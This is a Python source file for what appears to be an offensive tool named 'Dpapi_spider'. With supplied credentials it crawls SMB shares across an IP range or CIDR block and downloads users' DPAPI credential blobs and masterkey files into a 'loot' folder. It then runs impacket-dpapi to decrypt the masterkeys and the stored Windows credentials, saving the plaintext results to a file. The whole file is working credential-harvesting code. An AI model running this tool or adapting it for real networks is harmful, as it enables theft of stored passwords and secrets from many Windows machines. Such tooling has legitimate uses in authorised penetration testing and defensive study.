# TODO create automatic share name selection. Not hardcoded
from impacket.smbconnection import SMBConnection
import ipaddress
import os
import pathlib
import argparse
import subprocess


def prepare_ip_address(input: str):
    # check if file present
    result_ip_list = []
    if os.path.exists(input):
        with open(pathlib.Path(input), 'r') as IPs_file:
            for ip in IPs_file.readlines():
                result_ip_list.append(str(ip.strip()))
        return result_ip_list
    # check if CIDR presented
    elif '/' in input:
        print('have been presented CIDR')
        ip_list_from_CIDR = ipaddress.ip_network(input).hosts()
        for ip in ip_list_from_CIDR:
            result_ip_list.append(str(ip))
        return result_ip_list
    # if single ip presented
    else:
        return input

    # try:
    #     with open(input, 'r') as file:
    #         for line in file:
    #             yield line.rstrip('\n')
    # except FileNotFoundError:
    #     print(f'File {input} not found.')
    # except Exception as e:
    #     print(f'Error reading file {e}')

def connect_to_share(host, username, password):
    try:
        # Create SMB connection
        print(f"[*] Connecting to {host}...")
        smb_client = SMBConnection(host, host, sess_port=445)

        # Authenticate
        print(f"[*] Authenticating as {username}...")
        smb_client.login(username, password)
        if smb_client:
            print("[+] Successfully authenticated!")
        return smb_client

    except Exception as e:
        print(f"[-] Error: {e}")
        return None

# Return list [0 - directories in share_path, 1 - files in share_path]
def share_enumerate(smb_connector: SMBConnection, share_path):
    files_in_share_path = []
    directories_in_share_path = []
    list_path = smb_connector.listPath('\\Users', share_path + '*')
    for file in list_path:
        name = file.get_longname()
        if name not in ['.', '..']:
            if file.is_directory():
                # print(f"DIR:  {name}")
                directories_in_share_path.append(name)
            else:
                size = file.get_filesize()
                # print(f"FILE: {name} ({size} bytes)")
                files_in_share_path.append(name)
    return directories_in_share_path, files_in_share_path

def generate_downloading_path(smb_connector: SMBConnection, share_path):
    print(f'Crawling in {share_path}...')
    downloading_path = []
    list_path = smb_connector.listPath('\\Users', share_path + '*')
    for file in list_path:
        name = file.get_longname()
        if name not in ['.', '..']:
            if file.is_directory():
                sub_dir_list_path = smb_connector.listPath('\\Users', share_path + name + '\\*')
                for file in sub_dir_list_path:
                    f_name = file.get_longname()
                    if f_name not in ['.', '..']:
                        downloading_path.append(share_path + name + '\\' + f_name)
            else:
                downloading_path.append(share_path + name)
    return downloading_path

def generate_share_list(username):
    d_list = [f'\\{username}\\AppData\\Local\\Microsoft\\Credentials\\',
                 f'\\{username}\\AppData\\Roaming\\Microsoft\\Credentials\\',
                 f'\\{username}\\AppData\\Roaming\\Microsoft\\Protect\\']
    return d_list

def find_user_folders(root_folder):
    """
    Find all user folders in the IP address directories
    """
    user_folders = []

    # Look for IP address folders in root
    ip_folders = [f.path for f in os.scandir(root_folder) if f.is_dir()]

    for ip_folder in ip_folders:
        user_folder = os.path.join(ip_folder, "user")
        if os.path.exists(user_folder):
            user_folders.append(user_folder)
        else:
            # Also check if IP folder directly contains the user structure
            potential_paths = [
                user_folder,
                ip_folder  # in case IP folder is actually the user folder
            ]
            for path in potential_paths:
                if os.path.exists(os.path.join(path, "AppData")):
                    user_folders.append(path)
                    break

    return user_folders

def get_sid_from_structure(user_folder):
    """
    Extract SID from the folder structure
    """
    protect_path = os.path.join(user_folder, "AppData", "Roaming", "Microsoft", "Protect")

    if not os.path.exists(protect_path):
        return None

    # Look for SID folders (they start with S-1-5-)
    for item in os.listdir(protect_path):
        if item.startswith("S-1-5-") and os.path.isdir(os.path.join(protect_path, item)):
            return item

    return None

def find_dpapi_blobs(user_folder):
    """
    Find all DPAPI blob files in the user folder structure
    """
    blob_locations = [
        os.path.join(user_folder, "AppData", "Local", "Microsoft", "Credentials"),
        os.path.join(user_folder, "AppData", "Roaming", "Microsoft", "Credentials")
    ]

    blobs = []
    for location in blob_locations:
        if os.path.exists(location):
            for blob_file in os.listdir(location):
                blob_path = os.path.join(location, blob_file)
                if os.path.isfile(blob_path):
                    blobs.append(blob_path)

    return blobs

def find_masterkeys(user_folder, sid):
    """
    Find all masterkey files for the given SID
    """
    if not sid:
        return []

    masterkey_path = os.path.join(user_folder, "AppData", "Roaming", "Microsoft", "Protect", sid)

    if not os.path.exists(masterkey_path):
        return []

    masterkeys = []
    for mk_file in os.listdir(masterkey_path):
        mk_path = os.path.join(masterkey_path, mk_file)
        if os.path.isfile(mk_path):
            masterkeys.append(mk_path)

    return masterkeys



if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='Dpapi_spider', epilog='Now use dpapi_decryptor.py', allow_abbrev=False)
    parser.add_argument('-u', '--username', help='Username')
    parser.add_argument('-p', '--password', help='Password')
    parser.add_argument('-l', '--loot', help='Loot directory')
    parser.add_argument('IP', action='store', help='IP, CIDR, file with IPs line by line.')
    args = parser.parse_args()
    username = args.username
    password = args.password
    loot_dir = args.loot
    ips = prepare_ip_address(args.IP)

    final_ip_ist = []
    if type(ips) == str:
        final_ip_ist.append(ips)
    elif type(ips) == list:
        final_ip_ist = ips

    for ip in final_ip_ist:
        try:
            share_connector = connect_to_share(ip, username, password)
            for share in generate_share_list(username):
                share_path = generate_downloading_path(share_connector, share)
                for i in share_path:
                    print(f'Sharepath - {i}')
                    directory = ''
                    filename = ''
                    unix_path = pathlib.PureWindowsPath(i).as_posix()
                    print(f'Unix path style - {unix_path}')
                    directory += os.path.dirname(unix_path)
                    filename += os.path.basename(unix_path)
                    print(f'Directory - {loot_dir}{ip}{directory}')
                    print(f'Filename - {filename}')
                    if os.path.isdir(f'{loot_dir}{ip}{directory}'):
                        pass
                    else:
                        path = pathlib.Path(f'{loot_dir}{ip}{directory}')
                        path.mkdir(parents=True, exist_ok=True)
                    print(f'Saving path - {loot_dir}{ip}{directory}/{filename}')
                    print(f'share path in getFile() - {directory.replace('/', '\\')}\\{filename}')
                    with open(f'{loot_dir}{ip}{directory}/{filename}', 'wb') as local_file:
                        share_connector.getFile('\\Users', f'{directory.replace('/', '\\')}\\{filename}',
                                                local_file.write)
                    local_file.close()
        except Exception as e:
            print(e)

    for u_f_path in find_user_folders(loot_dir):
        sid = get_sid_from_structure(u_f_path)
        print(f' current SID: {sid}')
        masterkeys = find_masterkeys(u_f_path, sid)
        print(f' current masterkeys: {masterkeys}')
        for blob in find_dpapi_blobs(u_f_path):
            print(f' blob: {blob}')
            result = subprocess.run(['impacket-dpapi', 'credential', '-file', blob], capture_output=True, text=True)
            print(result.stdout)
            for line in result.stdout.splitlines():
                if 'Guid MasterKey' in line:
                    masterkey_base_filename = (line.split(':')[1]).lower().strip()
                    print(f' Extracted masterkey_name: {masterkey_base_filename}')
                    for mk_f_path in masterkeys:
                        if masterkey_base_filename in mk_f_path:
                            print(f'masterkey filepath: {mk_f_path}')
                            result = subprocess.run(['impacket-dpapi', 'masterkey', '-file', mk_f_path, '-sid', sid,
                                                    '-password', password], capture_output=True, text=True)
                            for line in result.stdout.splitlines():
                                if 'Decrypted key:' in line:
                                    decrypted_masterkey = (line.split(':')[1]).lower().strip()
            result = subprocess.run(['impacket-dpapi', 'credential', '-file', blob, '-key', decrypted_masterkey],
                                    capture_output=True, text=True)
            print(result.stdout)

            file = open(pathlib.Path(loot_dir + '/dpapi_result.txt'), 'a')
            file.write(result.stdout)
            file.close()